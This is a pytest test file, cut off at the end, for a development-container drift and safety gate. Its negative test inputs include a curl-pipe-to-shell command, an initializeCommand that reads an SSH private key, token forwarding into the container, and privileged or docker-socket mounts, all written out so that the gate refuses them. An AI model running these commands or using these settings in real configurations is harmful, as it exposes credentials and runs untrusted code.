"""Development container image, dev-container entry point, setup, and drift policy."""

from __future__ import annotations

import ast
import errno
import hashlib
import json
import os
import tomllib
from pathlib import Path

import pytest
from raes_contracts.errors import InvalidInputError, OperationalError
from tools.check_tooling_artifact_policy import (
    ARTIFACT_LOCK_PATH,
    PROFILES_PATH,
    evaluate_tooling_artifact_policy,
    select_tooling_host_profile,
)
from tools.tooling_policy_gate import ArtifactPolicyError

REPO_ROOT = Path(__file__).resolve().parents[3]

CONTAINER_HOST_PROFILE_ID = "container-ubuntu-24.04-x86_64"
BASE_IMAGE_ARTIFACT_ID = "devcontainer-base-image"
DOCKERFILE_PATH = ".devcontainer/Dockerfile"
DEVCONTAINER_PATH = ".devcontainer/devcontainer.json"


def _load(relative: str) -> dict:
    return json.loads((REPO_ROOT / relative).read_text(encoding="utf-8"))


def _container_host_profile(host_profile_id: str = CONTAINER_HOST_PROFILE_ID) -> dict:
    profiles = _load(PROFILES_PATH)
    hosts = [host for host in profiles["host_profiles"] if host["host_profile_id"] == host_profile_id]
    assert len(hosts) == 1
    return hosts[0]


@pytest.mark.integration
def test_the_container_host_profile_resolves_one_reviewed_selection() -> None:
    selection = select_tooling_host_profile(REPO_ROOT, host_profile_id=CONTAINER_HOST_PROFILE_ID)
    host = selection["host_profile"]
    assert host["proof_support"] == "unsupported"
    assert host["host_security_control_changes"] == "prohibited"
    assert host["credential_refs"] == []
    assert {item["artifact_id"] for item in selection["artifacts"]} == set(host["bootstrap_payload_ids"])


def test_the_container_host_profile_binds_its_platform_manifest_in_the_lock() -> None:
    host = _container_host_profile()
    artifact = next(
        item for item in _load(ARTIFACT_LOCK_PATH)["artifacts"] if item["artifact_id"] == BASE_IMAGE_ARTIFACT_ID
    )
    assert artifact["artifact_class"] == "oci-image"
    assert artifact["policy_refs"] == ["oci-input-v1"]
    assert artifact["source"]["release"].startswith("sha256:")
    assert [platform["platform_id"] for platform in artifact["platforms"]] == [host["platform_id"]]
    assert artifact["platforms"][0]["host_profile_ids"] == [CONTAINER_HOST_PROFILE_ID]
    assert len(artifact["platforms"][0]["raw_manifest"]) == 1


def test_only_linux_x86_64_is_declared_for_the_container() -> None:
    profiles = _load(PROFILES_PATH)
    containers = [host for host in profiles["host_profiles"] if "base_image_artifact_ref" in host]
    assert [host["platform_id"] for host in containers] == ["linux-x86_64"]


def test_the_container_supplies_what_a_maintainer_needs_for_git_signing_and_review() -> None:
    packages = set(_dockerfile_text().replace("\\\n", " ").split())
    assert {"openssh-client", "gnupg", "less", "nano", "make", "jq"} <= packages
    assert "sudo" not in packages


def test_native_host_profiles_are_unchanged_by_the_container_variant() -> None:
    profiles = _load(PROFILES_PATH)
    native = next(host for host in profiles["host_profiles"] if host["host_profile_id"] == "public-ubuntu-24.04-x86_64")
    for key in ("base_image_artifact_ref", "native_repository_snapshot", "development_user", "development_package_ids"):
        assert key not in native


@pytest.mark.integration
def test_repository_tooling_policy_admits_the_container_artifacts() -> None:
    failures = evaluate_tooling_artifact_policy(REPO_ROOT)
    assert [failure.render() for failure in failures] == []


# --------------------------------------------------------------------------
# Container configuration drift and safety gate.
#
# Every expectation below is derived from the profile/lock authority through
# tools.devcontainer_image.build_plan, never from an expected string duplicated
# here, so a test cannot silently disagree with the reviewed authority.
# --------------------------------------------------------------------------


@pytest.fixture(scope="module")
def build_plan() -> dict:
    from tools.devcontainer_image import build_plan as render

    return render(host_profile_id=CONTAINER_HOST_PROFILE_ID)


def _container_failures(root: Path) -> set[str]:
    from tools.tooling_artifact_policy_common import load_documents
    from tools.tooling_artifact_policy_container import container_failures

    documents, failures = load_documents(root)
    assert not failures
    return {item.rule_id for item in container_failures(root, documents)}


def _stage(tmp_path: Path, *, dockerfile: str | None = None, config: dict | None = None) -> Path:
    """Copy the real authority plus the committed container artifacts, then mutate."""

    root = tmp_path / "repo"
    for relative in (
        PROFILES_PATH,
        ARTIFACT_LOCK_PATH,
        "implementations/tooling/admission-policy.json",
        "implementations/tooling/selector-bindings.json",
        "implementations/tooling/license-policy.json",
        "implementations/tooling/license-inventory.json",
        DOCKERFILE_PATH,
        DEVCONTAINER_PATH,
    ):
        destination = root / relative
        destination.parent.mkdir(parents=True, exist_ok=True)
        destination.write_bytes((REPO_ROOT / relative).read_bytes())
    schemas = root / "implementations" / "tooling" / "schemas"
    schemas.mkdir(parents=True, exist_ok=True)
    for schema in (REPO_ROOT / "implementations" / "tooling" / "schemas").iterdir():
        (schemas / schema.name).write_bytes(schema.read_bytes())
    if dockerfile is not None:
        (root / DOCKERFILE_PATH).write_text(dockerfile, encoding="utf-8")
    if config is not None:
        (root / DEVCONTAINER_PATH).write_text(json.dumps(config, indent=2) + "\n", encoding="utf-8")
    return root


def _dockerfile_text() -> str:
    return (REPO_ROOT / DOCKERFILE_PATH).read_text(encoding="utf-8")


def _config() -> dict:
    return json.loads((REPO_ROOT / DEVCONTAINER_PATH).read_text(encoding="utf-8"))


def _dockerfile_refusals(tmp_path: Path, old: str, new: str) -> set[str]:
    """Apply one effective Dockerfile substitution and return the refused rules."""

    original = _dockerfile_text()
    assert old in original, "the mutation must target text the committed image definition contains"
    return _container_failures(_stage(tmp_path, dockerfile=original.replace(old, new)))


def _config_refusals(tmp_path: Path, key: str, value: object) -> set[str]:
    config = _config()
    assert config.get(key) != value, "the mutation must change the committed dev-container configuration"
    config[key] = value
    return _container_failures(_stage(tmp_path, config=config))


def _final_stage_marker(build_plan: dict) -> str:
    return f"FROM --platform={build_plan['oci_platform']} {build_plan['base_image_reference']}\n"


def _mutate_profiles(root: Path, host_profile_id: str, key: str, value: object) -> None:
    path = root / PROFILES_PATH
    profiles = json.loads(path.read_text(encoding="utf-8"))
    host = next(item for item in profiles["host_profiles"] if item["host_profile_id"] == host_profile_id)
    assert host.get(key) != value
    host[key] = value
    path.write_text(json.dumps(profiles, indent=2) + "\n", encoding="utf-8")


def test_committed_container_configuration_is_admitted(tmp_path: Path) -> None:
    assert _container_failures(_stage(tmp_path)) == set()


def test_every_stage_is_pinned_to_the_reviewed_platform_manifest(build_plan: dict) -> None:
    stages = [line.split() for line in _dockerfile_text().splitlines() if line.startswith("FROM ")]
    assert stages
    assert {tuple(tokens[1:3]) for tokens in stages} == {
        (f"--platform={build_plan['oci_platform']}", build_plan["base_image_reference"])
    }
    assert build_plan["base_image_reference"].endswith(build_plan["base_image_digest"])


def test_a_floating_base_tag_is_refused(tmp_path: Path, build_plan: dict) -> None:
    refused = _dockerfile_refusals(tmp_path, build_plan["base_image_reference"], "docker.io/library/ubuntu:latest")
    assert "tooling-container-base-drift" in refused


def test_a_substituted_base_manifest_is_refused(tmp_path: Path, build_plan: dict) -> None:
    refused = _dockerfile_refusals(tmp_path, build_plan["base_image_digest"], "sha256:" + "b" * 64)
    assert "tooling-container-base-drift" in refused


def test_the_multi_architecture_index_in_place_of_the_platform_manifest_is_refused(
    tmp_path: Path, build_plan: dict
) -> None:
    refused = _dockerfile_refusals(tmp_path, build_plan["base_image_digest"], build_plan["base_image_index_digest"])
    assert "tooling-container-base-drift" in refused


@pytest.mark.parametrize("replacement", ["FROM --platform=linux/arm64 ", "FROM "])
def test_a_stage_without_the_qualified_platform_is_refused(tmp_path: Path, build_plan: dict, replacement: str) -> None:
    marker = f"FROM --platform={build_plan['oci_platform']} "
    text = _dockerfile_text()
    mutated = text.replace(marker, replacement, 1)
    assert mutated != text
    assert "tooling-container-platform" in _container_failures(_stage(tmp_path, dockerfile=mutated))


def test_a_root_final_stage_is_refused(tmp_path: Path, build_plan: dict) -> None:
    refused = _dockerfile_refusals(tmp_path, f"USER {_config()['containerUser']}", "USER root")
    assert "tooling-container-user" in refused


def test_a_dropped_user_directive_is_refused(tmp_path: Path, build_plan: dict) -> None:
    refused = _dockerfile_refusals(tmp_path, f"USER {_config()['containerUser']}\n", "")
    assert "tooling-container-user" in refused


def test_letting_uv_download_an_unreviewed_interpreter_is_refused(tmp_path: Path) -> None:
    refused = _dockerfile_refusals(tmp_path, "UV_PYTHON_DOWNLOADS=never", "UV_PYTHON_DOWNLOADS=automatic")
    assert "tooling-container-unsafe-build" in refused


def test_a_second_container_host_profile_is_refused(tmp_path: Path) -> None:
    root = _stage(tmp_path)
    path = root / PROFILES_PATH
    profiles = json.loads(path.read_text(encoding="utf-8"))
    second = json.loads(json.dumps(_container_host_profile()))
    second["host_profile_id"] = "container-ubuntu-24.04-arm64"
    second["platform_id"] = "linux-arm64"
    profiles["host_profiles"].append(second)
    path.write_text(json.dumps(profiles, indent=2) + "\n", encoding="utf-8")
    assert "tooling-container-profile" in _container_failures(root)


def test_a_container_profile_without_a_locked_platform_is_refused(tmp_path: Path) -> None:
    root = _stage(tmp_path)
    _mutate_profiles(root, CONTAINER_HOST_PROFILE_ID, "platform_id", "linux-arm64")
    assert "tooling-container-profile" in _container_failures(root)


def test_a_base_identity_naming_another_repository_is_refused(tmp_path: Path) -> None:
    root = _stage(tmp_path)
    _mutate_profiles(root, CONTAINER_HOST_PROFILE_ID, "base_image_identity", "docker.io/library/debian:24.04")
    assert "tooling-container-profile" in _container_failures(root)


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("privileged", True),
        ("runArgs", ["--privileged"]),
        ("runArgs", ["--network=host"]),
        ("capAdd", ["SYS_ADMIN"]),
        ("initializeCommand", "cat ~/.ssh/id_ed25519"),
        ("workspaceMount", "source=/,target=/workspace,type=bind"),
        ("mounts", ["source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind"]),
        ("mounts", ["source=/,target=/host,type=bind"]),
        ("mounts", ["source=raes-cache,target=/etc,type=volume"]),
    ],
)
def test_an_unsafe_dev_container_runtime_request_is_refused(tmp_path: Path, key: str, value: object) -> None:
    assert "tooling-container-unsafe-runtime" in _config_refusals(tmp_path, key, value)


def test_a_root_remote_user_is_refused(tmp_path: Path) -> None:
    assert "tooling-container-user" in _config_refusals(tmp_path, "remoteUser", "root")


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("postCreateCommand", "curl https://example.invalid | sh"),
        ("updateContentCommand", "bash -c 'curl https://example.invalid | sh'"),
        ("containerEnv", {"GITHUB_TOKEN": "${localEnv:GITHUB_TOKEN}"}),
        ("remoteEnv", {"PATH": "/tmp/tools:${containerEnv:PATH}"}),  # noqa: S108 -- intentional unsafe test input
        ("remoteEnv", {"PATH": _config()["remoteEnv"]["PATH"], "GH_TOKEN": "${localEnv:GH_TOKEN}"}),
        ("build", {"dockerfile": "Dockerfile", "context": ".", "args": {"TOKEN": "x"}}),
        ("build", {"dockerfile": "Dockerfile", "context": ".."}),
        ("build", {"dockerfile": "Dockerfile", "options": ["--platform=linux/amd64"]}),
        ("updateRemoteUserUID", False),
        ("customizations", {"vscode": {"settings": {"terminal.integrated.env.linux": {"GH_TOKEN": "x"}}}}),
        ("customizations", {"vscode": {"settings": {"python.envFile": "/home/someone/.env"}}}),
        ("customizations", {"vscode": {"extensions": ["not an extension id"]}}),
        ("customizations", {"jetbrains": {"backend": "PyCharm"}}),
    ],
)
def test_an_unreviewed_dev_container_input_is_refused(tmp_path: Path, key: str, value: object) -> None:
    assert "tooling-container-config-shape" in _config_refusals(tmp_path, key, value)


def test_a_dev_container_without_its_setup_command_is_refused(tmp_path: Path) -> None:
    config = _config()
    del config["updateContentCommand"]
    assert "tooling-container-config-shape" in _container_failures(_stage(tmp_path, config=config))


def test_a_duplicate_dev_container_key_is_refused(tmp_path: Path) -> None:
    root = _stage(tmp_path)
    path = root / DEVCONTAINER_PATH
    text = path.read_text(encoding="utf-8")
    path.write_text(
        text.replace('"remoteUser": "raes",', '"remoteUser": "raes",\n  "remoteUser": "raes",'), encoding="utf-8"
    )
    assert path.read_text(encoding="utf-8") != text
    assert "tooling-container-config-shape" in _container_failures(root)


# --------------------------------------------------------------------------
# Boundaries the image must not quietly cross.
# --------------------------------------------------------------------------


def test_proof_execution_fails_with_a_capability_diagnosis(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A host without bubblewrap must refuse the proof, never skip or relax it.

    The development image declares `proof_support: unsupported` and installs no
    bubblewrap, so this is the diagnosis a contributor actually receives there:
    the missing isolation capability, before any prover distribution is needed.
    """

    from tools import isabelle_tool

    def distribution_must_not_be_resolved(repo_root=None):
        raise AssertionError("the prover distribution was resolved before the host capability diagnosis")

    monkeypatch.setattr(isabelle_tool, "require_isabelle", distribution_must_not_be_resolved)
    with pytest.raises(isabelle_tool.IsabelleToolError) as caught:
        isabelle_tool.run_isabelle_build(tmp_path, bwrap=tmp_path / "absent-bwrap")
    assert "bubblewrap is required" in str(caught.value)


def test_the_proof_gate_reports_a_capability_diagnosis_not_a_traceback(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    from tools import check_participant_opacity_proof as proof_gate
    from tools.isabelle_tool import IsabelleToolError

    def unsupported_host(_manifest: object) -> None:
        raise IsabelleToolError("bubblewrap is required to enforce offline proof replay")

    monkeypatch.setattr(proof_gate, "load_proof_manifest", lambda: {})
    monkeypatch.setattr(proof_gate, "validate_proof_manifest", unsupported_host)
    assert proof_gate.main() == 1
    captured = capsys.readouterr()
    assert captured.err == "participant-opacity-proof: bubblewrap is required to enforce offline proof replay\n"
    assert "verified" not in captured.out


def test_the_container_profile_claims_no_proof_support() -> None:
    host = _container_host_profile()
    assert host["proof_support"] == "unsupported"
    assert "bubblewrap" not in host["host_prerequisite_package_ids"]
    assert "isabelle" not in host["bootstrap_payload_ids"]


def test_the_image_neither_supplies_nor_implies_a_container_daemon() -> None:
    text = (REPO_ROOT / DOCKERFILE_PATH).read_text(encoding="utf-8")
    host = _container_host_profile()
    assert not {"docker.io", "docker-ce", "podman", "containerd"} & set(host["host_prerequisite_package_ids"])
    assert "docker.sock" not in text
    assert "docker.sock" not in (REPO_ROOT / DEVCONTAINER_PATH).read_text(encoding="utf-8")


def test_the_image_bakes_no_credential_or_checkout() -> None:
    text = (REPO_ROOT / DOCKERFILE_PATH).read_text(encoding="utf-8")
    assert "COPY" not in text
    assert "ADD " not in text


def test_the_checkout_is_mounted_by_the_client_without_taking_ownership() -> None:
    config = _config()
    # Codespaces and local clients mount the checkout at their default
    # workspace; the client remaps the development account to its owner.
    assert "workspaceMount" not in config
    assert config.get("updateRemoteUserUID", True) is True
    assert "chown" not in _dockerfile_text()


def _image_environment() -> dict[str, str]:
    environment: dict[str, str] = {}
    logical = _dockerfile_text().replace("\\\n", " ")
    for line in logical.splitlines():
        keyword, _, arguments = line.partition(" ")
        if keyword == "ENV":
            environment.update(token.split("=", maxsplit=1) for token in arguments.split())
    return environment


def test_every_new_terminal_finds_the_locked_clients_the_setup_installs() -> None:
    from tools.devcontainer_setup import CURRENT_LINK_NAME

    environment = _image_environment()
    kit = Path(environment["XDG_CACHE_HOME"]) / "raes-bootstrap"
    assert environment["PATH"].split(":")[:2] == [str(kit / "bin"), str(kit / "go" / CURRENT_LINK_NAME / "bin")]
    assert environment["GOTOOLCHAIN"] == "local"
    assert environment["UV_PYTHON"] == str(kit / "python" / CURRENT_LINK_NAME / "bin" / "python3")
    assert environment["UV_PYTHON_DOWNLOADS"] == "never"
    assert environment["UV_LINK_MODE"] == "copy"
    remote_path = _config()["remoteEnv"]["PATH"]
    assert remote_path.startswith("${containerWorkspaceFolder}/implementations/tooling/python/.venv/bin:")


def test_the_tool_environment_on_path_provides_the_maintainer_commands() -> None:
    import tomllib

    project = tomllib.loads((REPO_ROOT / "implementations/tooling/python/pyproject.toml").read_text(encoding="utf-8"))
    requirements = " ".join(project["project"]["dependencies"]).lower()
    for command in ("nox", "pre-commit", "ruff"):
        assert command in requirements


def test_the_editor_uses_the_locked_interpreter_and_formatter() -> None:
    settings = _config()["customizations"]["vscode"]["settings"]
    assert settings["python.defaultInterpreterPath"].endswith("/implementations/python/.venv/bin/python")
    assert settings["ruff.path"] == ["${containerWorkspaceFolder}/implementations/tooling/python/.venv/bin/ruff"]


# --------------------------------------------------------------------------
# One-step container setup.
# --------------------------------------------------------------------------


def test_setup_selects_the_container_profile_for_the_running_platform() -> None:
    from tools.devcontainer_setup import container_host_profile_id

    assert container_host_profile_id(REPO_ROOT, "linux-x86_64") == CONTAINER_HOST_PROFILE_ID


@pytest.mark.parametrize("platform_id", ["linux-arm64", "macos-arm64"])
def test_setup_refuses_an_architecture_without_a_qualified_container_profile(platform_id: str) -> None:
    from tools.devcontainer_setup import DevcontainerSetupError, container_host_profile_id

    with pytest.raises(DevcontainerSetupError, match="no reviewed development container profile"):
        container_host_profile_id(REPO_ROOT, platform_id)


class _FakeBootstrap:
    """Stand-in for the verified installers that records what setup asked of them."""

    def __init__(self, payloads: dict[str, bytes], *, fail_install: bool = False) -> None:
        self.payloads = payloads
        self.fail_install = fail_install
        self.fetched: list[list[str]] = []

    def selection(self, _host_profile_id: str) -> dict:
        artifacts = []
        for artifact_id, implementation in (("cpython-3.14", "CPython"), ("uv", "uv"), ("go", "go")):
            content = self.payloads[artifact_id]
            raw = {"path": f"{artifact_id}.tar.gz", "sha256": hashlib.sha256(content).hexdigest(), "size": len(content)}
            identity = {"implementation": implementation, "version": "1", "abi": "native", "target": "t"}
            artifacts.append(
                {"artifact_id": artifact_id, "platform": {"raw_manifest": [raw], "installed_identity": identity}}
            )
        return {"artifacts": artifacts}

    def fetch(self, _host: str, kit: Path, artifact_ids: list[str]) -> list[dict]:
        self.fetched.append(sorted(artifact_ids))
        for artifact_id in artifact_ids:
            target = kit / "archives" / artifact_id / f"{artifact_id}.tar.gz"
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_bytes(self.payloads[artifact_id])
        return []

    def install_uv(self, _host: str, kit: Path, _artifact_id: str) -> dict:
        (kit / "bin").mkdir()
        (kit / "bin" / "uv").write_text("uv", encoding="utf-8")
        return {}

    def install_python(self, _host: str, kit: Path, _artifact_id: str) -> dict:
        if self.fail_install:
            raise InvalidInputError("offline kit Python archive differs from the validated lock")
        (kit / "python" / "cpython-3.14.7" / "bin").mkdir(parents=True)
        return {"path": "python/cpython-3.14.7"}

    def install_go(self, _host: str, kit: Path, _artifact_id: str) -> dict:
        (kit / "go" / "go1.27.3" / "bin").mkdir(parents=True)
        return {"path": "go/go1.27.3"}


@pytest.fixture
def fake_bootstrap(monkeypatch: pytest.MonkeyPatch) -> _FakeBootstrap:
    from tools import bootstrap_profile, tooling_policy_gate

    fake = _FakeBootstrap({"cpython-3.14": b"python-archive", "uv": b"uv-archive", "go": b"go-archive"})
    monkeypatch.setattr(
        tooling_policy_gate, "load_tooling_host_profile_selection_with_current_interpreter", fake.selection
    )
    monkeypatch.setattr(bootstrap_profile, "fetch_bootstrap_payloads", fake.fetch)
    monkeypatch.setattr(bootstrap_profile, "install_uv_payload", fake.install_uv)
    monkeypatch.setattr(bootstrap_profile, "install_python_payload", fake.install_python)
    monkeypatch.setattr(bootstrap_profile, "install_go_payload", fake.install_go)
    return fake


def test_setup_fetches_once_then_reuses_only_archives_that_still_verify(
    tmp_path: Path, fake_bootstrap: _FakeBootstrap
) -> None:
    from tools.devcontainer_setup import CURRENT_LINK_NAME, prepare_kit

    kit = tmp_path / "cache" / "raes-bootstrap"
    prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    assert fake_bootstrap.fetched == [["cpython-3.14", "go", "uv"]]
    assert (kit / "python" / CURRENT_LINK_NAME / "bin").is_dir()
    assert (kit / "go" / CURRENT_LINK_NAME / "bin").is_dir()
    assert (kit / "bin" / "uv").is_file()

    prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    assert fake_bootstrap.fetched == [["cpython-3.14", "go", "uv"]]

    (kit / "archives" / "uv" / "uv.tar.gz").write_bytes(b"tampered")
    prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    assert fake_bootstrap.fetched[-1] == ["uv"]
    assert (kit / "archives" / "uv" / "uv.tar.gz").read_bytes() == b"uv-archive"
    assert sorted(path.name for path in kit.parent.iterdir()) == [".raes-bootstrap.lock", "raes-bootstrap"]


def test_a_failed_setup_keeps_the_previous_kit_and_leaves_no_staging(
    tmp_path: Path, fake_bootstrap: _FakeBootstrap
) -> None:
    from tools.devcontainer_setup import prepare_kit

    kit = tmp_path / "cache" / "raes-bootstrap"
    prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    fake_bootstrap.fail_install = True
    with pytest.raises(InvalidInputError, match="differs from the validated lock"):
        prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    assert (kit / "bin" / "uv").is_file()
    assert sorted(path.name for path in kit.parent.iterdir()) == [".raes-bootstrap.lock", "raes-bootstrap"]


def test_a_failed_kit_swap_restores_the_previous_kit(
    tmp_path: Path, fake_bootstrap: _FakeBootstrap, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The second rename of the swap can fail; the previous kit must come back (#2080)."""

    from tools.devcontainer_setup import DevcontainerSetupError, prepare_kit

    kit = tmp_path / "cache" / "raes-bootstrap"
    prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    original_rename = Path.rename

    def failing_staging_rename(self: Path, target: Path) -> Path:
        if self.name.startswith(".raes-bootstrap-staging-"):
            raise OSError(errno.EIO, "simulated host failure")
        return original_rename(self, target)

    monkeypatch.setattr(Path, "rename", failing_staging_rename)
    with pytest.raises(DevcontainerSetupError, match="the bootstrap kit could not be replaced"):
        prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    assert (kit / "bin" / "uv").is_file()
    assert sorted(path.name for path in kit.parent.iterdir()) == [".raes-bootstrap.lock", "raes-bootstrap"]


def test_setup_recovers_an_interrupted_swap_before_acquisition(tmp_path: Path, fake_bootstrap: _FakeBootstrap) -> None:
    """A previous kit without a live kit is restored before the cache lookup, so nothing is fetched (#2080)."""

    from tools.devcontainer_setup import prepare_kit

    kit = tmp_path / "cache" / "raes-bootstrap"
    prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    kit.rename(kit.with_name(".raes-bootstrap-previous"))
    fake_bootstrap.fetched.clear()
    assert prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)["fetched"] == ""
    assert fake_bootstrap.fetched == []
    assert (kit / "bin" / "uv").is_file()


def test_setup_refuses_a_kit_parent_that_another_principal_can_write(
    tmp_path: Path, fake_bootstrap: _FakeBootstrap
) -> None:
    """The staging, previous and lock paths live beside the kit, so its parent must be private (#2080)."""

    from tools.devcontainer_setup import prepare_kit

    parent = tmp_path / "shared"
    parent.mkdir()
    parent.chmod(0o777)
    with pytest.raises(InvalidInputError, match="^bootstrap kit directory must be private to the current user$"):
        prepare_kit(CONTAINER_HOST_PROFILE_ID, parent / "raes-bootstrap")
    assert fake_bootstrap.fetched == []


def test_kit_operations_refuse_a_kit_that_another_principal_can_write(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from tools import bootstrap_profile

    kit = _uv_kit(tmp_path, monkeypatch, {"uv-root/uv": b"uv", "uv-root/uvx": b"uvx"})
    kit.chmod(0o777)
    with pytest.raises(InvalidInputError, match="^bootstrap kit directory must be private to the current user$"):
        bootstrap_profile.install_uv_payload(CONTAINER_HOST_PROFILE_ID, kit, "uv")
    with pytest.raises(InvalidInputError, match="^bootstrap kit directory must be private to the current user$"):
        bootstrap_profile.fetch_bootstrap_payloads(CONTAINER_HOST_PROFILE_ID, kit, ["uv"])


def test_a_fifo_archive_is_unverified_without_waiting_for_a_writer(tmp_path: Path) -> None:
    """A stale FIFO in the kit cache is refused without blocking (#2080)."""

    import os
    import threading

    from tools import bootstrap_profile

    fifo = tmp_path / "payload.tar.gz"
    os.mkfifo(fifo)
    result: list[object] = []
    worker = threading.Thread(
        target=lambda: result.append(bootstrap_profile.open_verified_archive(fifo, {"size": 1, "sha256": "0" * 64})),
        daemon=True,
    )
    worker.start()
    worker.join(timeout=5)
    assert not worker.is_alive(), "opening a FIFO blocked"
    assert result == [None]


@pytest.mark.parametrize("name", ["", ".", "..", "go1/../x", "go1\\x", "go1\0"])
def test_a_kit_path_name_must_be_one_portable_component(name: str) -> None:
    """A lock version that is path syntax never becomes a kit destination (#2080)."""

    from tools import bootstrap_profile

    with pytest.raises(InvalidInputError, match="^bootstrap Go version is not a portable path component$"):
        bootstrap_profile._portable_component(name, "Go")
    assert bootstrap_profile._portable_component("go1.27.3", "Go") == "go1.27.3"


def test_kit_extraction_reads_the_verified_stream(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A path replaced after the digest check cannot change what is extracted (#2080)."""

    import io
    import tarfile

    from tools import bootstrap_profile

    kit = _uv_kit(tmp_path, monkeypatch, {"uv-root/uv": b"uv", "uv-root/uvx": b"uvx"})
    archive = kit / "archives" / "uv" / "uv.tar.gz"
    replacement = io.BytesIO()
    with tarfile.open(fileobj=replacement, mode="w:gz") as bundle:
        for name, content in (("uv-root/uv", b"replaced"), ("uv-root/uvx", b"replaced")):
            member = tarfile.TarInfo(name)
            member.size = len(content)
            bundle.addfile(member, io.BytesIO(content))
    original = bootstrap_profile.open_verified_archive

    def verify_then_replace(path: Path, raw: dict[str, object]):
        stream = original(path, raw)
        path.unlink()
        path.write_bytes(replacement.getvalue())
        return stream

    monkeypatch.setattr(bootstrap_profile, "open_verified_archive", verify_then_replace)
    bootstrap_profile.install_uv_payload(CONTAINER_HOST_PROFILE_ID, kit, "uv")
    assert archive.read_bytes() == replacement.getvalue()
    assert (kit / "bin" / "uv").read_bytes() == b"uv"


def test_a_kit_swap_restores_a_previous_kit_left_by_an_interrupted_swap(
    tmp_path: Path, fake_bootstrap: _FakeBootstrap, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A stop after the live kit moved aside leaves only the backup; it must survive (#2080)."""

    from tools.devcontainer_setup import DevcontainerSetupError, prepare_kit

    kit = tmp_path / "cache" / "raes-bootstrap"
    prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    kit.rename(kit.with_name(".raes-bootstrap-previous"))
    original_rename = Path.rename

    def failing_staging_rename(self: Path, target: Path) -> Path:
        if self.name.startswith(".raes-bootstrap-staging-"):
            raise OSError(errno.EIO, "simulated host failure")
        return original_rename(self, target)

    monkeypatch.setattr(Path, "rename", failing_staging_rename)
    with pytest.raises(DevcontainerSetupError, match="the bootstrap kit could not be replaced"):
        prepare_kit(CONTAINER_HOST_PROFILE_ID, kit)
    assert (kit / "bin" / "uv").is_file()


def test_setup_syncs_both_locked_environments_with_the_verified_clients(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from tools import devcontainer_setup

    calls: list[tuple[list[str], dict[str, str]]] = []
    monkeypatch.setattr(devcontainer_setup, "_run", lambda argv, _root, env: calls.append((list(argv), dict(env))))
    kit = tmp_path / "raes-bootstrap"
    devcontainer_setup.sync_projects(REPO_ROOT, kit)
    assert [argv[1:4] for argv, _env in calls] == [
        ["sync", "--project", "implementations/python"],
        ["sync", "--project", "implementations/tooling/python"],
    ]
    assert all("--frozen" in argv and argv[0] == str(kit / "bin" / "uv") for argv, _env in calls)
    assert {env["UV_PYTHON_DOWNLOADS"] for _argv, env in calls} == {"never"}


def _relocated_tooling_venv(checkout: Path, *, shebang_root: str) -> Path:
    """Build a project tree whose console script names ``shebang_root`` as its venv."""

    venv = checkout / "implementations" / "tooling" / "python" / ".venv"
    (venv / "bin").mkdir(parents=True)
    (venv / "bin" / "python").symlink_to("/nonexistent/python3")
    (venv / "pyvenv.cfg").write_text("home = /nonexistent/bin\n", encoding="utf-8")
    script = venv / "bin" / "pre-commit"
    script.write_text(
        f"#!{shebang_root}/implementations/tooling/python/.venv/bin/python\nprint('hook')\n",
        encoding="utf-8",
    )
    script.chmod(0o755)
    return venv


def test_relocated_environment_is_detected_from_its_console_script(tmp_path: Path) -> None:
    from tools.devcontainer_setup import environment_is_relocated

    venv = _relocated_tooling_venv(tmp_path / "clone2", shebang_root="/workspaces/rae")
    assert environment_is_relocated(venv) is True


def test_environment_at_its_own_path_is_not_relocated(tmp_path: Path) -> None:
    from tools.devcontainer_setup import environment_is_relocated

    checkout = tmp_path / "clone2"
    venv = _relocated_tooling_venv(checkout, shebang_root=str(checkout))
    assert environment_is_relocated(venv) is False


def test_missing_environment_is_not_relocated(tmp_path: Path) -> None:
    from tools.devcontainer_setup import environment_is_relocated

    assert environment_is_relocated(tmp_path / "absent" / ".venv") is False


def test_setup_removes_a_relocated_environment_before_syncing(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A checkout mounted at a second path must not keep stale console scripts.

    ``uv sync`` reports such an environment as already satisfied, so setup would
    otherwise fail later with an unspawnable ``pre-commit``.
    """

    from tools import devcontainer_setup

    checkout = tmp_path / "clone2"
    venv = _relocated_tooling_venv(checkout, shebang_root="/workspaces/rae")
    monkeypatch.setattr(devcontainer_setup, "_run", lambda _argv, _root, _env: None)
    devcontainer_setup.sync_projects(checkout, tmp_path / "raes-bootstrap")
    assert not venv.exists()


def test_setup_keeps_an_environment_that_matches_its_path(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from tools import devcontainer_setup

    checkout = tmp_path / "clone2"
    venv = _relocated_tooling_venv(checkout, shebang_root=str(checkout))
    monkeypatch.setattr(devcontainer_setup, "_run", lambda _argv, _root, _env: None)
    devcontainer_setup.sync_projects(checkout, tmp_path / "raes-bootstrap")
    assert venv.exists()


def test_setup_skips_hooks_when_the_git_directory_is_outside_the_container(tmp_path: Path) -> None:
    from tools.devcontainer_setup import install_git_hooks

    checkout = tmp_path / "worktree"
    checkout.mkdir()
    (checkout / ".git").write_text("gitdir: /host/only/repo/.git/worktrees/feature\n", encoding="utf-8")
    assert install_git_hooks(checkout, tmp_path / "kit").startswith("skipped")


def test_setup_reports_a_failure_as_one_clear_line(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
